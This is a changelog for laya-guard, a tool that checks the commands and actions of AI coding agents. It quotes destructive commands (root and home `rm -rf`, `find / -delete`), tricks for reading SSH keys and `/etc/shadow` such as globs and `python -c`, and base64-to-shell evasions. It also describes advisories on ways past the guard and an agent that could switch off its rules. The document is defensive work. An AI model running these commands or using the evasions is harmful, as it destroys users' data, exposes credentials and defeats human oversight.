# Changelog

All notable changes to this project are documented here. Versions follow
[Semantic Versioning](https://semver.org/).

## [Unreleased]

## [0.9.0] - 2026-12-29

**`pip install laya-guardrail` no longer installs the model.** The hooks and the server need
`pip install 'laya-guardrail[model]'`. Upgrading with pip keeps the packages you have; a fresh environment, `pipx` or
`uv tool` needs the extra. Without it `laya-guard serve` stops and says so.

### Added

- **`uvx laya-guardrail audit`**: what your agents already ran, in one line, without the model. Only the rules judge, over
  the last 30 days: what they hold the full hook holds too, and commands no rule matched are counted instead of guessed
  at. `--rules` does the same when the model is installed.
- **`laya-guard audit --share [FILE.html]`**: a card that says in plain words how many commands were worth a second look and
  why, with none of your commands, paths or project names in it. With a file, it is also a page that saves a PNG.
- A `laya-guardrail` command, the same as `laya-guard`.

### Changed

- **The plain package has one dependency, PyYAML.** `laya` (PyTorch), `fastapi` and `uvicorn` moved to the `model` extra.
- `laya-guard audit` without the model reports rules only, no longer heuristics standing in for the model.

### Fixed

- **`task-…` is no longer blocked as an API key**: the `sk-` pattern matched the end of a word (`task-12345678abc`,
  `disk-images2026`). On a month of real commands this was 116 of 119 `secrets-leak` blocks.
- **`curl` to a `.shop` address no longer matches the remote-script rule**, which blocked it with the server down. The
  model may still ask about it.
- `laya-guard audit` no longer passes control characters in a command on to the terminal.
- `laya-guard audit` counts the calls a resumed session copied from the earlier one once.

## [0.8.5] - 2026-12-23

The Claude desktop app's background computer use (`app_click`, `app_type`, `app_batch` and the rest) is judged by what
each step does in the app, instead of being read as plain text. If you use `--desktop computer-use`, run
`laya-guard desktop setup` again after updating.

### Added

- **A swarm-protect row in the incident benchmark (#112)**: 0.6.1 (formerly claude-safety-guards), run with its own
  plugin hooks. It holds 7/13 incidents and 28/30 evasions and allows 50/50 everyday commands; the eight misses are listed
  in [bench/](bench/README.md).

### Changed

- **The incident benchmark was re-run on one machine**, with laya-guard 0.8.4 and a time for swarm-protect. No guard's
  answers changed; every time in the table is new.

### Fixed

- **The Claude desktop app's computer use is judged by its own rules** (`--desktop computer-use`): `app_click`,
  `app_type`, `app_menu`, `app_batch`, `computer_batch` and the clipboard tools were not recognized and went to the model
  as plain text, which let clicks by element index and clicks inside a batch through unseen, and asked about every
  screenshot when the server was down. A click is now judged by the title the last screenshot listed, every step of a
  batch is judged, and what can't be told is asked about. Run `laya-guard desktop setup` again: the new helper looks up
  the file or button at a place of a background window, and without it clicks on files in Finder are asked about.
- **More of what such a call can do is asked about**: a drag by where it ends, typing into a password field, pasting or
  pressing Return in a terminal app, opening a recent file, and a click at a point after another action when nothing
  shows what is there now.
- **Typing a dangerous command into an app is asked about**, and blocked in a terminal app when the call names it.
  `hold_key` is judged like a key press, and a drag that names no start by what is under the pointer.
- **The benchmark runner reads failed hooks and times several hooks as Claude Code does**: a hook with
  `onFailure: "block"` that crashes, times out or prints invalid JSON counts as a block, not as letting the command run,
  and a guard's hooks run at the same time instead of one after another. Saved answers no longer hold the local path of
  the clone.

## [0.8.4] - 2026-12-21

An `rm -rf` or `find -delete` of the root or the home folder run from `python -c` or `node -e` code, and more
spellings of a root or home `find -delete`, are blocked by the rules, online and offline, instead of being left to the
model.

### Fixed

- **Wrapped destructive filesystem commands (#50)**: the `destructive-fs` policy now catches root and home-directory
  deletions inside `python -c` and `node -e` calls, and `find` deletions using `-type f` or `-type d`.
- **More root and home deletes from code and `find` (#114)**: the command that `python -c` or `node -e` code runs is
  read out of the code and judged like any other: argv lists (`subprocess.run(['rm','-rf','/'])`, `spawnSync`), f-strings,
  `find` or `cd ~ && rm -rf *` given to `os.system`, and `sh -c` given as argv. `find` with `-print` before `-delete`,
  `sudo -u USER find` (and `--user`), `find -L /`, and a start path through `..` (`find /..`) are blocked too. String
  escapes are decoded first (`os.system('rm -rf \x2f')`). `subprocess.run('rm -rf /')` without `shell=True`, printed or
  commented calls, and `sudo -l` (it only lists) are no longer blocked, since they run nothing.

## [0.8.3] - 2026-12-07

A glob aimed at a protected file, or a search of a whole home folder, is asked about even when the model allows it.

### Security

- **Protected-file globs and whole-home searches are always asked about** ([GHSA-cx56-24g2-mmv3](https://github.com/scs0209/laya-guard/security/advisories/GHSA-cx56-24g2-mmv3)).
  0.8.2 took these commands out of the safe lane, but the model then allowed them online: it scored
  `rg --glob 'id_rs?' ~` at 0.001, `grep -r --include='id_rs?' . ~` at 0.12 and `grep -r . ~` at 0.003. A command
  with a glob that has letters of its own and matches a protected name (`id_rs?`, `.ss?`, `.*`), or a grep, rg,
  findstr or Select-String over a home folder or the root, now gets at least review (policy `protected-glob`), like
  the original PoC. A bare `*` (`cat *`, `ls *`, `grep foo *`) still leaves the safe lane but keeps the model's
  verdict.

## [0.8.2] - 2026-12-07

A search tool's own file filter, or a search of a whole home folder, no longer reads a protected file past the
safe-command lane.

### Security

- **Filtered and whole-home searches leave the safe lane** ([GHSA-cx56-24g2-mmv3](https://github.com/scs0209/laya-guard/security/advisories/GHSA-cx56-24g2-mmv3)).
  0.8.1 skipped quoted globs because the shell leaves them alone, but grep and rg expand the glob in a filename filter
  themselves: `grep -r --include='id_rs?' . ~` and `rg --glob 'id_rs?' ~` print `~/.ssh/id_rsa` and were still
  allowed. A glob is now matched against the protected names whether it is quoted or not, and so is each value of an
  option (`--include=`, `--glob`, `-g`, `--iglob`, `--type-add`, braces spelled out). A grep, rg, findstr or
  Select-String over a whole home folder or the root (`grep -r . ~`, `rg . /`, `/Users/NAME`, `C:\Users\NAME`) goes
  to the model too, since it reads every protected file under it. Searches of a project folder and filters like
  `--include='*.py'` stay in the lane; a quoted glob that names a protected file, such as `cat "~/.ss?/id_rs?"`, now
  leaves it (PowerShell expands one). Reported by kentkins.

## [0.8.1] - 2026-12-07

A glob can no longer spell a protected path past the safe-command lane.

### Security

- **Globbed protected paths leave the safe lane** ([GHSA-cx56-24g2-mmv3](https://github.com/scs0209/laya-guard/security/advisories/GHSA-cx56-24g2-mmv3)).
  The safe lane allowed a command without the model when its text named no protected path, but a glob the shell
  expands names one without its letters: `cat ~/.ss?/id_rs?` reads `~/.ssh/id_rsa`, `cat /etc/shado[w]` reads
  `/etc/shadow`, and both were allowed online and offline. Each word with an unquoted `*`, `?` or `[` is now matched,
  part by part, against the protected names, and one that can reach them goes to the model (asked about offline).
  `src/*.py`, `tests/test_*.py` and quoted globs stay in the lane; a bare `*` leaves it. Reported by kentkins.

## [0.8.0] - 2026-11-16

Browser tools and desktop computer use are judged too, and the model (revision 2) also judges desktop clicks.

### Added

- **Browser tools** (`laya-guard install claude-code --browser`): the Claude app's built-in browser, Claude in Chrome,
  chrome-devtools MCP and Playwright MCP are judged by their fields, by rules alone (no model): secrets typed, in a URL
  or in a page script are blocked, and so are a script that reads cookies or storage and sends something out and an
  upload of a protected path; a site not on the list (`browser.yaml`, localhost always on it), a card number or
  password field, a click or Enter described as paying, ordering, deleting or sending, an upload and an installer or
  archive download are asked about. `browser_batch` is judged step by step. A click without a description follows
  `unlabeled_clicks` (allow by default). The hook now sends the input of a tool that is neither Bash nor a file tool
  as it is (`tool_input`), and `laya-guard check --input-json` reads it.
- **Desktop computer use** (macOS, `laya-guard install claude-code --desktop SERVER`): a computer-use call names
  screen coordinates, so right before it runs a small Accessibility helper (`laya-guard desktop setup` builds it,
  `laya-guard desktop check` shows what it sees; it only reads) says what is there. A click or drag on a file under a
  protected path, Return or cmd+O on a selected one, or typing its path follows `protect.yaml`; a click on a button
  named like paying, deleting or sending is asked about; typed secrets are blocked; a click is asked about when the
  screen can't be read. `LAYA_GUARD_AX_SCALE` maps a server's screenshot pixels to screen points.
  [Peekaboo](https://github.com/openclaw/Peekaboo)'s MCP tools are read too: a click by name is looked up in the
  target app (and Finder), a click by element ID gets its label from the last `see` in the agent's transcript (the hook
  now passes `transcript_path`), and `press`, `type`, `paste`, `menu` and `dialog` follow the same rules; its `agent`
  and `analyze` tools are asked about.
- **A blocked browser or desktop call shows a notification**: a block asks nobody, so macOS shows the reason (never
  what was typed or clicked), or `LAYA_GUARD_ALERT_CMD` runs with `LAYA_GUARD_ALERT_KIND=blocked`.
  `LAYA_GUARD_NOTIFY=dialog` shows it as an alert in the middle of the screen instead of a banner (it closes itself
  after 30 seconds); `LAYA_GUARD_NOTIFY=0` turns it off.
- **The model as a second opinion on the desktop** (`LAYA_GUARD_DESKTOP_MODEL=1`, off by default): text a desktop
  agent types, its cmd/ctrl/option shortcuts and its clicks on a labeled element, when the rules allow them, are also
  shown to the Laya model, which can raise them to a review (`desktop-model`) but never to a block. Plain keys stay with
  the rules.
- **Desktop button words**: besides the browser's list (pay, delete, send, ...), a desktop click on a button named like
  replying, forwarding, pushing, reverting, discarding, overwriting, replacing, leaving or uninstalling (and the Korean
  words for them) is asked about, with or without the model.

### Changed

- **The model is revision 2 of `laya-guard-multilingual` (`6c5d9ae`)**: it continues from the first revision with
  desktop clicks added to its training (`finetune/desktop_data.py`, with a held-out click set in
  `eval/testset_desktop.jsonl`). Against the first revision, no end-to-end verdict on the benchmark and eval sets got
  worse and five got better (`npx tsc --noEmit` is allowed, a `find $HOME … id_rsa` search is held). On the click set,
  whose button labels it never saw, it lets 23 of 25 ordinary clicks through (the first revision: 8) and holds 30 of 31
  risky ones (31). On the clicks of its validation split it held 14 of 17 that should be asked about; most of those
  shared a button label with training clicks in other apps, so that figure is kinder than a fresh set would be (`build.py`
  now groups clicks by label). The button words above hold the clicks it let through. Model card on the Hub.

### Fixed

- **Unicode look-alikes no longer bypass the rules (#95)**: `judge()` and `judge_offline()` judge the command as
  written and, when NFKC changes it, folded too, and the stricter verdict stands. Folded, a full-width `ｒｍ -rf /` hits
  the regex floor, `cd app ＆＆ npm test` splits into two commands (so its package.json check runs) and `cat i | ｓｈ`
  reaches the whole-string regex. As written, it is what the shell runs, so folding never lowers a verdict: `＃`, `＂`,
  `＇` and `＼` can't hide `npm test` in `ls ＃; npm test`, and `cd ａｐｐ` has the scripts of ａｐｐ checked, not app.
  The length limit reads the text as written. Package scripts and the dashboard's policy list read both forms too.
  NFKC also folds full-width punctuation (`；` to `;`), so text a shell would only print — `echo 'note；rm -rf /'` —
  can match a block rule: accepted, because whatever layer normalizes Unicode before running it is exactly the threat
  being guarded against.
- Allow only `chmod +x`, `chmod u+x` and `chmod a+x` on relative project paths; absolute, home, parent-traversal and `.git/` targets, numeric modes and flags stay outside the safe lane.

## [0.7.1] - 2026-11-03

Commands that print a credential or put a transaction on chain are asked about by the rules, not left to the model.

### Fixed

- **Commands that print a credential or put a transaction on chain are asked about by the rules** (#102). They used to
  reach only the model, which had never seen a Foundry command: `cast wallet decrypt-keystore deployer` (prints the
  account's private key) was allowed, and `forge script` scored the same with or without `--broadcast`.
  - `credential-read` (now "Credential read") also covers `cast wallet decrypt-keystore` / `cast wallet dk` and
    `gh auth token`, which name no file.
  - `payment-action` also covers on-chain transactions: `forge script … --broadcast`, `cast send`, `cast publish`.
    `forge script` without `--broadcast` and read-only calls (`cast call`, `cast balance`) stay with the model.

### Changed

- A new logo (#91): the dashboard's sidebar shows it and the dashboard has a favicon (inline, since its page loads
  nothing else); the README, the Space page and its thumbnail use it too.

## [0.7.0] - 2026-11-02

The model step runs a Laya fine-tuned for laya-guard's question: it allows more everyday commands and holds more
attacks on its own, and the tools that made it are in `finetune/` for training it on your own commands.

### Added

- **Tools to fine-tune the model on your own commands** ([finetune/](finetune/README.md)): pull the shell commands
  your agents ran from their transcripts (only the project folders you name, never one with an `--exclude` word,
  secrets, keys, passwords in URLs and flags, and the home path masked, nothing equal or similar to an evaluation
  case), see which ones the rules already decide, label the rest against a written guide (labels are keyed by a hash
  of the command, so they never move), build the training files with the exact question laya-guard asks, train on a
  free Colab GPU, and compare with the base model on the benchmark and eval sets. Your data stays in `train/`, which
  git ignores and only you can read. They made the model below in three runs: the first got stricter on ordinary
  commands (25 → 23 of 50 allowed by the model alone), the second let a Windows drive wipe and a delete hidden behind
  a comment through, and the third is the one laya-guard runs.

### Changed

- **The model step runs a fine-tuned Laya** ([laya-guard-multilingual](https://huggingface.co/Ayaannnnnnn/laya-guard-multilingual)):
  Laya's multilingual checkpoint fine-tuned on laya-guard's allow / review / block question, from masked commands in
  the author's personal-project agent sessions and written examples, none copying an evaluation case. It is pinned to
  one Hub revision and its files' SHA-256, so a changed upload is refused. `LAYA_GUARD_MODEL=base` runs the original
  Laya; a Hub id or a folder runs that. The first `serve` downloads it (~650 MB).
  - Model alone, on sets never used for training: everyday commands allowed 25 → 44 of 50, attacks held 32 → 39 of 43,
    eval shell set 42 → 61 of 71, Korean set 27 → 27 of 30.
  - End to end: benchmark everyday commands 46 → 48 of 50 (`rm -rf dist`, `rm -rf node_modules/.cache` and `mv` no
    longer asked; `chmod +x scripts/build.sh` now asked), incidents 13/13 and evasions 30/30 unchanged; real-model
    gates: shell 69 → 70 of 71, Korean 30 → 29 of 30 (a request to summarize an issue is now asked about).
  - The criteria set before training asked for no end-to-end regression; two verdicts got worse (the two named above,
    both a question where there was none). It was adopted because nothing that should be held got through.
  - If the pinned files fail their check, the model isn't run and the calls it would judge are asked about (not
    guessed by the heuristics) until a restart; `/health` reports the model's state (`model.ok`, `error`,
    `integrity`). The first model load is done once even when calls arrive together, and `service install` keeps
    `LAYA_GUARD_MODEL`.

## [0.6.2] - 2026-11-02

A blocked command stays blocked however the shell is told to run it, the Claude Code hook answers about twice as
fast, and a benchmark against other command guards.

### Added

- **An incident benchmark against other command guards** ([bench/](bench/README.md)). The seven replayed incidents,
  30 shell evasions of the same harms (`r''m`, a target in a variable, `${IFS}`, base64 into `sh`, force-push
  forms…) and 50 everyday agent commands go to laya-guard, dcg 0.15.3, cc-safety-net 2.6.18 and shellfirm 0.3.10.
  Each guard is installed by its own Claude Code installer into its own temporary HOME, gets the JSON Claude Code
  sends a PreToolUse hook, and is read with Claude Code's rules (exit 2/deny/block, ask, otherwise run).
  `bash bench/setup.sh && python bench/run.py`; raw answers in `bench/results/`. laya-guard held 13/13 incidents and
  30/30 evasions (22 of the 43 by blocking, after the changes below; 11 before), and asked about 4 of 50 everyday
  commands; dcg held 5/13 and 26/30 and blocked 2
  everyday ones, and 9/13 and 28/30 with three of its opt-in packs on, and 50/50 everyday when the two held commands
  are allowed for the project (separate rows). Five credential-reading cases and two native Windows commands sent as
  Bash are counted apart in a by-kind table. The page says plainly that the set was written by laya-guard's author.

### Changed

- **The Claude Code hook answers about twice as fast** (#85). It used to start `python3` six or seven times per call
  (one per field it read, ~20 ms each); now twice, one to read the hook input and one to read the answer. Through the
  installed hook on the benchmark's 97 cases, the median went from 171 ms to 71 ms on main, with every decision the
  same, and the old and new hooks give the same exit code, output, request and offline fallback on 768 combinations of
  input, server answer and settings.
- **A blocked command written another way is blocked too** (#86). The regexes also read the command the way the shell
  runs it: quotes inside a word (`r''m`), an escaped letter (`\rm`), `/bin/rm`, `${IFS}`, `eval "…"`, `$'…'`, brace
  lists (`{rm,-rf,~/}`), `env FOO=bar` and `command` before the command, a variable used as the command (`x=rm; $x`,
  `${x:+rm}`), `echo … | xargs [-n 1|-I{}] cmd`, and a literal base64 string from `echo` or `printf` decoded into `sh`
  or `sh -c "$(…)"`. What the shell wouldn't run isn't read as run (`| bash -n`, a variable after `unset`, `'*'`).
  These used to reach only the model, and a block the model reaches alone becomes a question in Claude Code, Cursor,
  Qwen Code and Copilot CLI, so the less obvious form got the softer answer. The safe lane and the model still read
  the command as written. In the benchmark, laya-guard now blocks 20 of the 30 evasions instead of 9, and the
  everyday commands, incidents and eval gates are unchanged.
- `destructive-fs` also blocks `find ~ -delete` / `find / -delete` with no filter but depth options, `rm -rf *`
  right after `cd ~`, `pushd ~`, a bare `cd`, `cd $HOME` or `cd /`, and Python or Perl removing `/`.
- `mass-delete` (asks) also covers `rm -rf` of a folder right under the home directory (`~/Documents`, `~/.config`)
  and Python or Perl removing the home directory (`shutil.rmtree`, `rmtree`, `remove_tree`). These can move to block
  once they're seen not to catch ordinary work.

- The guide says where the rules stop and the model takes over
  ([What the rules catch](docs/guide/how-it-works.md#what-the-rules-catch-and-what-they-leave-to-the-model)): a
  rewrite the shell does from the text alone is the rules' job; anything that needs a command to run or the machine to
  be read first is left to the model and the OS sandbox; a false block outranks a missed rewrite.
- CI holds that line (`tests/test_rule_line.py`, no model): a rule blocking an ordinary command fails the PR, so does a
  rewrite in `tests/data/rewrites_blocked.jsonl` that is no longer blocked, and so does any change to what the rules
  answer for the 271 reference commands unless `tests/data/rule_verdicts.json` is updated with it
  (`python scripts/rule_snapshot.py --update`).

### Fixed

- In a chain, a block a rule reached now outranks one only the model reached with a higher risk. The model's became a
  question in the agents that ask, so `cd ~ && rm -rf *` was asked about although its rule blocks.

## [0.6.1] - 2026-10-23

A force-push hole closed, and a page where anyone can try the guard without installing it.

### Added

- **A web trial page** ([space/](space/README.md)), for a Hugging Face Gradio Space: paste a command, pick the agent
  whose hook you want (Claude Code, Cursor, Codex, Gemini CLI), and see the verdict, the policy, the risk, what decided
  it and each step (how the command was split, which rule matched, whether the model ran). It is its own small app,
  one page and `POST /api/judge` on `gr.Server` (the judging in `space/trial.py`), not `laya-guard serve`, whose
  dashboard can change agent settings and must stay on localhost. Commands are judged in memory and not logged; 4,000
  characters and 20 requests a minute per visitor. A free account can only host a Gradio Space on ZeroGPU, so it
  runs there with the model on CPU and never asks for a GPU. `judge_traced()` takes `ask=` like `judge()`.

### Fixed

- **`git push -f origin main` and `git push origin +main` were allowed.** The force-push pattern
  (`git push\s.*\s-f`) needed two spaces before `-f`, and a `+` refspec wasn't covered. Now `--force*`, `-f` (also
  inside `-uf`) and `+ref`, quoted or not, are `mass-delete` reviews; the arguments stop at a shell separator, so
  `git push origin main && rm -rf build` isn't read as a force push.

## [0.6.0] - 2026-10-23

Replaying a day of real Claude Code commands showed the guard getting in the way: about a quarter blocked and half
reviewed, almost all by the model alone on ordinary commands. This release adds the tool that found it,
`laya-guard audit`, so you can run the same check on your own sessions before installing anything, and cuts the
noise it found: no model-only blocks for agents that can ask instead, and a safe lane that reads pipelines, quotes,
scripts, variables and read-only git/gh the way agents write them. Along the way it closes gaps the old lane had,
such as `d=~; rm -rf $d` and `PATH=/tmp/evil`.

### Added

- **`laya-guard audit`: what the hook would have held, from the commands your agents already ran.** It reads Claude
  Code's (`~/.claude/projects`) and Codex's (`~/.codex/sessions`, or `CODEX_HOME`) transcripts, judges every shell
  command the way that agent's hook would (Claude Code as `user` with `ask`, Codex as `tool` without, both held to the
  protected paths), and lists the reviews and blocks, worst first, the same command grouped. `--since 24h` (default),
  `7d`, `all`; `--agent`; `--redact` shows reasons instead of commands; `--json`. Nothing is logged or sent: the
  verdict log and the dashboard never see these judgments. It is how the overblocking below was found.
  [Guide](docs/guide/audit.md).

### Changed

- **Far fewer false blocks on the commands agents really write.** Replaying a day of real Claude Code commands, about
  a quarter were blocked, nearly all by the model alone and nearly all ordinary: `sed -n 1,80p f` at 0.99,
  `ls src | head` at 0.82, `grep -n "a\|b" f | cut -c1-80`, most heredocs for `python3 -`. A threshold couldn't fix it
  (the scores were 0.8-1.0), so three things changed:
  - **The model asks where an agent can ask.** For Claude Code, Cursor, Qwen Code and Copilot CLI, whose adapters turn
    a review into a permission prompt, a block only the model (or its heuristic stand-in) reached becomes a review.
    Block-level patterns and protected paths still block. For the agents that let a review through with a note, the
    model's block stands, since a review there would run the command. `judge(..., ask=True)`; the server sets it from
    the adapter's `agent`.
  - **The safe-command lane takes what agents add.** A pipeline whose every stage is safe (`grep x f | head`), output
    thrown away or merged (`2>/dev/null`, `2>&1`), and quoted text (`grep -o '[^|]*'`, `"a\|b"`) no longer close it.
    New read-only entries: `cut`, `sort` (not `-o`), `uniq` (flags only), `tr`, `nl`, `diff`, `stat`, `file`,
    `sed -n N,Mp`, `find` (with `-execdir`, `-ok`, `-delete`, `-fprint*` now risky flags), a bare `X=value`, `unset`,
    a `for … in` header, `[ … ]`/`test`, and `.venv/bin/python -m pytest` (a `python` on PATH or in `venv`/`.venv`/`env`
    only, not `./tools/python`). Because the shell removes quotes before the program reads its arguments, a command
    must pass the risky-flag, sensitive-path and list checks with the quotes taken out too: `find . -ex'ec' …`,
    `sort '-o' out in` and `sed -n 1p -i f` go to the model.
  - **A script is split into its commands.** Lines of a multi-line script are judged one by one like a one-line chain
    (a heredoc's body stays with its command, `then`/`do`/`fi` are syntax), and a command that only carries Korean
    text (`grep "검색어" src`) is now treated as a command, not Korean prose.
  On a sample of 200 of those real commands, judged as the Claude Code hook now judges them: blocks went from about
  58 to 0, commands decided without the model from 10 to 60. Reviews are still about half, because the model scores
  many ordinary commands high; that is the model, and it is not fixed here. Unchanged: shell set 69/71 (tool and
  user), Korean 30/30, incident replays 13/13.
- **Fewer reviews of ordinary commands: variables, assignments, loops and read-only git/gh reach the safe lane.**
  `laya-guard audit` on a day of real Claude Code commands found 1,020 of 1,022 reviews came from the model alone,
  and a large share were commands the lane closed on for syntax: `sed -n 300,360p $f`, `ls $d`, a one-line
  `for …; do …; done` whose `do` and `done` were judged as commands, `X=1 pytest`, `export A=b`, `git fetch`,
  `gh pr checks`, a commit message in a quoted heredoc.
  - A variable set earlier in the same command to a plain value is read as that value, by the lane and by the
    regexes (`for f in a b; do head $f; done` is checked for `a` and `b`). This also closes a gap: `d=~; rm -rf $d` is
    now blocked as `rm -rf ~`, and `f=~/.ssh/id_rsa; cat $f` is a `credential-read` review. A variable we can't follow
    (`$1`, `$(…)`, the environment, one `read` later) still closes the lane.
  - Assignments and `export` run nothing, unless the name changes what runs (`PATH`, `LD_PRELOAD`, `DYLD_*`, `GIT_*`,
    `*_OPTIONS`, `*_COMMAND`, `BASH_ENV`, `IFS`, `PAGER`…). The old bare `X=value` entry let `PATH=/tmp/evil` in; now
    it goes to the model.
  - `do`/`done`/`then`/`fi` are syntax on one line too; `X="a b"` no longer stops a chain from being split.
  - A heredoc whose body the shell doesn't expand (`git commit -F - <<'EOF'`) is data for its command.
  - New entries: `git rev-parse`/`check-ignore`/`ls-files`/`ls-remote`/`merge-base`/`blame`/`describe`, `git fetch`
    of a remote and branch names only (no `--prune`, no refspec like `main:main`, no `--force`), `git remote -v`,
    `gh pr view`/`checks`/`list`/`diff`, `gh issue`/`run`/`release` `view`/`list`, `gh api` with no method or body,
    `jq`, `seq`, `printf` (not `-v` or a `%n` format, which set a variable), `date` (not `-s`), `break`, `continue`. With a variable,
    `npm run $s` has the package.json script its value names checked (`s=test` checks `scripts.test`).
  On the same 1,840 real commands judged as the Claude Code hook judges them, reviews went from 53.2% to 44.6% (161
  reviews became allows, 2 became regex blocks, 3 allows became reviews when a chain that used to go whole to the
  model was split). Adding context to the model's input was tried and dropped: it allowed 58 of 200 reviewed real
  commands but held 9 instead of 11 of the incident commands and let `cd ~/.ssh && cat id_rsa` through. What is left is
  mostly code the agent runs (`python3 - <<EOF`, `npx …`), outward actions (`git push`, PR merges, `gh api -X PATCH`)
  and the model's scores on English shell. Unchanged: shell set 69/71 (tool and user, real model), Korean 30/30,
  incident replays 13/13.

## [0.5.2] - 2026-10-19

Protected paths reach the agents' own OS sandboxes, so a script that reads `~/.ssh` is refused by the kernel, not just
a command that names it; and the commands behind seven real agent incidents are replayed, which found a delete hidden
in a GraphQL call and overblocked Windows commands, both fixed.

### Added

- **Real incident replays.** `eval/run_incidents.py` judges the commands behind seven publicly reported AI coding agent
  incidents (a Claude Code home directory wipe, an Antigravity drive wipe, Gemini CLI losing a folder of files, the Nx
  "s1ngularity" packages, the Amazon Q wiper prompt, PocketOS's database deleted through Railway's API, and Replit's
  database deletion, which published no command) through the route a hook calls. With the real model 0.5.1 held 12
  of the 13 scored commands; the miss got the rule below, and with it all 13 are held. It also showed Windows commands
  being overblocked (fixed below). Per incident, with sources and whether that agent would actually have been stopped:
  [docs/guide/incidents.md](docs/guide/incidents.md).
- **`laya-guard sandbox <agent>`: the protected paths in the agent's own OS sandbox.** The hook only sees a
  command's text; a script or child process reading `~/.ssh` gets past it, and the agents' sandboxes stop writes but
  leave reads open by default. This turns the sandbox on and denies the protected paths: Claude Code
  (`sandbox.filesystem.denyRead`/`denyWrite`), Codex (a permissions profile), Copilot CLI (`deniedPaths`), Gemini CLI
  and Qwen Code (a Seatbelt profile per project, macOS), and Cursor (sandbox on; it can't deny reads). It shows the
  change first, backs up the file, lists what that sandbox can't take (left to the hook), and `--remove` takes out
  exactly what it added. Checked on macOS with Claude Code 2.1.280 (a real session), Codex 0.163.0, Gemini CLI 0.20.0
  and Qwen Code 0.25.2. `laya-guard run -- <agent>` runs an agent with no sandbox of its own (OpenCode, Amp, ...)
  inside Anthropic's sandbox-runtime (`srt`). [docs/guide/sandbox.md](docs/guide/sandbox.md).

### Fixed

- **Windows commands get the safe-command lane.** A backslash is a shell metacharacter to the lane, so every command
  with a Windows path (`cd src\app`, `mkdir "..\new project"`) and every cmd/PowerShell command (`dir`) went to the
  model, which blocked them at tool-source thresholds while their POSIX twins were allowed instantly. A backslash
  between two path parts is now read as a separator, cmd's `%VAR%` counts like `$VAR`, and the list has `dir`, `type`,
  `findstr`, `where`, `md`, `cd /d`, `Get-ChildItem`, `Get-Content`, `Get-Location`, `Set-Location`, `Select-String`
  and `New-Item -ItemType Directory`. A command must also be clean with the backslashes dropped, the way a POSIX shell
  reads them, so `cat ~/.s\sh/id_r\sa` and `git log --out\put=x` still go to the model, and the Windows credential
  stores (the registry hives under `System32\config`, their `RegBack` and `repair` copies, `NTDS\ntds.dit`) count as
  sensitive paths. On 37 everyday Windows commands, blocks went from 9 to 4 and
  reviews from 13 to 2 (the 4 left are blocked on POSIX too); none of 21 dangerous Windows commands changed verdict.

### Security

- **A write to laya-guard's own rules is reviewed.** `~/.config/laya-guard/**` (your `protect.yaml`, the sandbox
  record) joins the default protected paths, write only, like the agent's own settings and hooks: an agent told to
  delete a rule would otherwise switch the protection off from then on. You edit the file as before. It also goes
  into every sandbox `laya-guard sandbox` sets up, and `laya-guard run` denies writing there outright.
- **A delete inside an API request body is reviewed.** PocketOS lost its production database to one curl call carrying
  a GraphQL `mutation { volumeDelete(...) }`, which the model scored 0.00, while `curl -X DELETE` to the same kind of
  resource was blocked. `mass-delete` now also matches a GraphQL mutation field that deletes and is called with
  arguments, and a JSON `method` / `action` / `operation` / `command` that deletes (`{"method": "deleteDatabase"}`), in
  any command that carries the body. It is review-level, so the model still judges. The verb has to be a word of the
  name (`deleteRepository`, `delete_users`, `projects.delete`, `volumeDelete`), so `undelete`, `GetDeletedItems` and
  `getDropRate` don't count, nor do input fields like `deletedAt: null` or JSON Patch's `{"op": "remove"}`. Real-model
  shell (69/71) and Korean (30/30) evals are unchanged.

## [0.5.1] - 2026-10-19

Shell commands are now held to the same protected paths as Claude Code's file tools, so reading a key file through
`python -c`, or `cd /etc && cat shadow`, gets the review a `Read` of it gets.

### Security

- **Shell commands are held to the protected paths.** They used to be judged as text only: `protect.yaml` applied to
  Claude Code's file tools, so `Read ~/.ssh/id_rsa` was reviewed while
  `python -c "print(open('/home/me/.ssh/id_rsa').read())"` was allowed (risk 0.01 with the real model), and
  `cd /etc && cat shadow` passed as two safe commands. Now the paths a command's text names are checked too, for every
  agent, online and offline: the files its commands plainly read or change count with what is done to them, a relative
  path follows a plain `cd` (also with `builtin` or `command` in front) or a `pushd` to a directory, and any other
  path-like string (the code of `python -c`, an option's value) counts as a read. It only makes a verdict stricter. A
  command with more than 200 path-like strings is reviewed. Pointed out in a Reddit comment.
- `/etc/shadow` is protected by default: reading it is reviewed, changing it is blocked.

### Changed

- Commands that name a protected path now get at least review, like a file tool naming it: `source .env`,
  `ls ~/.ssh`, `ssh -i ~/.ssh/id_ed25519 host`.

## [0.5.0] - 2026-10-17

laya-guard now looks at files, not only commands. With `install claude-code --files`, Claude Code's file tools are
judged against protected paths (credential stores, `.env*`, private keys, shell startup files, `.git/hooks`). An opt-in
log records which files every supported agent's tool calls named, an optional macOS monitor adds what the agents'
processes really opened, and `laya-guard footprint` sums it up per project and suggests paths to protect. The verdict
log field `via` is renamed `verdict_source`.

### Added

- **`POST /guard` accepts an optional `tool_name`** (`Bash`, `Edit`, an MCP tool, …). It is logged in clear as
  `"tool_name"` in `verdicts.jsonl` (non-printable characters dropped, cut to 64 characters, `null` when absent) and
  `laya-guard stats` shows the top five tools, so you can tell which tools the blocks come from. The Claude Code hook
  sends it; the other adapters don't yet.
- **Protected paths for Claude Code's file tools.** `laya-guard install claude-code --files` also guards `Read`, `Edit`,
  `MultiEdit`, `Write`, `NotebookEdit`, `Glob` and `Grep`. A call is judged by the paths it names alone, against
  `protect.yaml` rules: credential stores (`~/.ssh`, `~/.aws`, …), `.env*` files and private keys are reviewed when read,
  credential stores are blocked when changed, and writes to the agent's own user-level settings and hooks are reviewed.
  Add rules in `~/.config/laya-guard/protect.yaml` (globs, `read`/`write`, `review`/`block`, `except`; edits apply to the
  next call). It is a rule lane: no model, and the path is never written to the verdict log. Paths are checked as named
  and through symlinks and `..`, ignoring case. `POST /guard` takes `paths`, `laya-guard check` takes `--tool-name` and
  `--path`, and the hook's offline fallback applies the same rules. It sees declared access only: a file read inside a
  shell command, a script or a child process never reaches it. Writes to shell startup files (`~/.bashrc`, `~/.zshrc`,
  `~/.profile`, …) and to `.git/hooks/**` are reviewed too: a payload put there runs by itself later. A call that names
  more than 50 paths, or a path over 4096 characters, is reviewed (policy `protected-path`, verdict source `limit`)
  rather than having the extra paths skipped.

- **An opt-in log of which files an agent's tool calls named.** `laya-guard activity on` starts it; `laya-guard activity`
  shows the state and the latest events, `activity off` stops it. One line per file in
  `~/.local/share/laya-guard/file-activity.jsonl` (owner-only; `LAYA_GUARD_FILE_ACTIVITY_PATH` moves it):
